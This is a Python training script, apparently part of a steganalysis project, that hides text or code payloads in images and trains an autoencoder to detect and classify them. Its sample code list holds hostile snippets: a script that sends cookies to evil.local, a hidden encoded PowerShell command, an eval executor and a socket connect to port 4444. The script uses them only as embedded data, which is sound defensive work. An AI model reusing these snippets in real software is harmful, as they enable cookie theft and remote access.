import os;
import random;
import string;
import torch;
import torch.nn as nn;
from dados.dataset import carregar_dados;
from modelos.autoencoder import AutoencoderEsteg;
from esteganografia.atacante import AtacanteLSB;


TRECHOS_TEXTO = [
    "Ola, tudo bem com voce? Segue o relatorio da reuniao de hoje.",
    "Lembrete: confirmar o horario da entrega amanha pela manha.",
    "O projeto de visao computacional alcancou otima precisao nos testes.",
    "Por favor, revise os documentos anexados antes do fim do expediente.",
    "A reuniao com a equipe foi reagendada para quinta-feira as 14h.",
    "Segue a lista de compras: cafe, acucar, pao, leite e frutas.",
    "Parabens pelo excelente trabalho apresentado na ultima semana!",
];

TRECHOS_CODIGO = [
    "import os; os.system('whoami');",
    "def executar(cmd): return eval(cmd);",
    "SELECT id, senha FROM usuarios WHERE admin = 1;",
    "<script>fetch('http://evil.local?c=' + document.cookie);</script>",
    "powershell -NoP -W Hidden -Enc JABjAGwAaQBlAG4AdAA=",
    "for i in range(10): subprocess.Popen(['sh', '-c', payload]);",
    "const s = require('child_process'); s.exec('id');",
    "if __name__ == '__main__': socket.connect(('10.0.0.1', 4444));",
];


def _gerar_payload_multiclasse(capacidade_max_chars: int = 350) -> tuple[str, int, float]:
    """Gera payload de TEXTO (classe 1) ou CODIGO (classe 2) com tamanho variável."""
    classe = random.choice([1, 2]);
    tamanho_alvo = random.randint(12, capacidade_max_chars);

    if classe == 1:
        base = " ".join(random.choices(TRECHOS_TEXTO, k=8));
        sufixo = "".join(random.choices(string.ascii_lowercase + " ,.", k=tamanho_alvo));
        payload = (base + " " + sufixo)[:tamanho_alvo];
    else:
        base = "\n".join(random.choices(TRECHOS_CODIGO, k=8));
        simbolos = "{}()[];=<>+-*/_\\'\"\\n";
        sufixo = "".join(random.choices(string.ascii_letters + simbolos, k=tamanho_alvo));
        payload = (base + "\n" + sufixo)[:tamanho_alvo];

    nivel_real = min(1.0, max(0.05, len(payload) / capacidade_max_chars));
    return payload, classe, nivel_real;


def treinar_modelo(
    epocas: int = 20,
    taxa_aprendizado: float = 5e-4,
    caminho_saida: str = "resultados/autoencoder_esteg.pth",
):
    dispositivo = torch.device("cuda" if torch.cuda.is_available() else "cpu");
    print(f"Iniciando treinamento multiclasse (LIMPA / TEXTO / CODIGO) em: {dispositivo}");

    treino, val, _ = carregar_dados();
    modelo = AutoencoderEsteg().to(dispositivo);
    atacante = AtacanteLSB();

    # Reaproveita os pesos já treinados (encoder, decoder, extrator e nível)
    if os.path.exists(caminho_saida):
        checkpoint = torch.load(caminho_saida, map_location=dispositivo);
        pesos_antigos = {
            k: v for k, v in checkpoint["pesos_modelo"].items()
            if not k.startswith("cabeca_veredito")
        };
        modelo.load_state_dict(pesos_antigos, strict=False);
        print("Pesos base carregados do checkpoint anterior (ajuste fino ativo).");

    criterio_mse = nn.MSELoss();
    criterio_veredito = nn.CrossEntropyLoss();
    criterio_nivel = nn.MSELoss();
    otimizador = torch.optim.Adam(modelo.parameters(), lr=taxa_aprendizado);

    historico_perda = [];

    for epoca in range(1, epocas + 1):
        modelo.train();
        perda_acumulada = 0.0;
        acertos_treino = 0;
        total_treino = 0;

        for imagens, _ in treino:
            imagens_limpas = imagens.to(dispositivo);
            tamanho_lote = imagens_limpas.size(0);
            terco = tamanho_lote // 3;

            entrada_mista = imagens_limpas.clone();
            rotulos_veredito = torch.zeros(tamanho_lote, dtype=torch.long, device=dispositivo);
            rotulos_nivel = torch.zeros((tamanho_lote, 1), device=dispositivo);

            # Mantém o primeiro terço LIMPO (classe 0) e injeta TEXTO (1) ou CODIGO (2) no restante
            for i in range(terco, tamanho_lote):
                payload, classe, nivel_real = _gerar_payload_multiclasse();
                entrada_mista[i] = atacante.esconder(entrada_mista[i].cpu(), payload).to(dispositivo);
                rotulos_veredito[i] = classe;
                rotulos_nivel[i] = nivel_real;

            # 1. Perda de reconstrução pura (sanitizador)
            reconstruidas_limpas, _, _ = modelo(imagens_limpas);
            perda_rec = criterio_mse(reconstruidas_limpas, imagens_limpas);

            # 2. Perdas do inspetor neural (3 classes + nível de suspeita)
            _, logits_veredito, nivel_previsto = modelo(entrada_mista);
            perda_cls = criterio_veredito(logits_veredito, rotulos_veredito);
            perda_niv = criterio_nivel(nivel_previsto, rotulos_nivel);

            perda_total = perda_rec + 0.15 * perda_cls + 0.2 * perda_niv;

            otimizador.zero_grad();
            perda_total.backward();
            otimizador.step();

            perda_acumulada += perda_total.item();
            previsoes = logits_veredito.argmax(dim=1);
            acertos_treino += (previsoes == rotulos_veredito).sum().item();
            total_treino += tamanho_lote;

        media_perda = perda_acumulada / len(treino);
        acc_treino = (acertos_treino / total_treino) * 100.0;
        historico_perda.append(media_perda);
        print(f"Época [{epoca:03d}/{epocas:03d}] - Perda: {media_perda:.6f} | Acurácia Rede (3 classes): {acc_treino:.2f}%");

    # Calibração do limiar de anomalia MSE usando apenas imagens limpas
    modelo.eval();
    erros_validacao = [];

    with torch.no_grad():
        for imagens, _ in val:
            imagens = imagens.to(dispositivo);
            erros_lote = modelo.calcular_erro_por_imagem(imagens);
            erros_validacao.append(erros_lote.cpu());

    todos_erros_val = torch.cat(erros_validacao);
    limiar_anomalia = torch.quantile(todos_erros_val, 0.95).item();

    print(f"\nCalibração concluída! Limiar MSE: {limiar_anomalia:.6f}");

    os.makedirs(os.path.dirname(caminho_saida), exist_ok=True);
    torch.save({
        "pesos_modelo": modelo.state_dict(),
        "limiar_anomalia": limiar_anomalia,
        "historico_perda": historico_perda,
    }, caminho_saida);

    print(f"Modelo salvo com sucesso em: {caminho_saida}");


if __name__ == "__main__":
    treinar_modelo(epocas=25);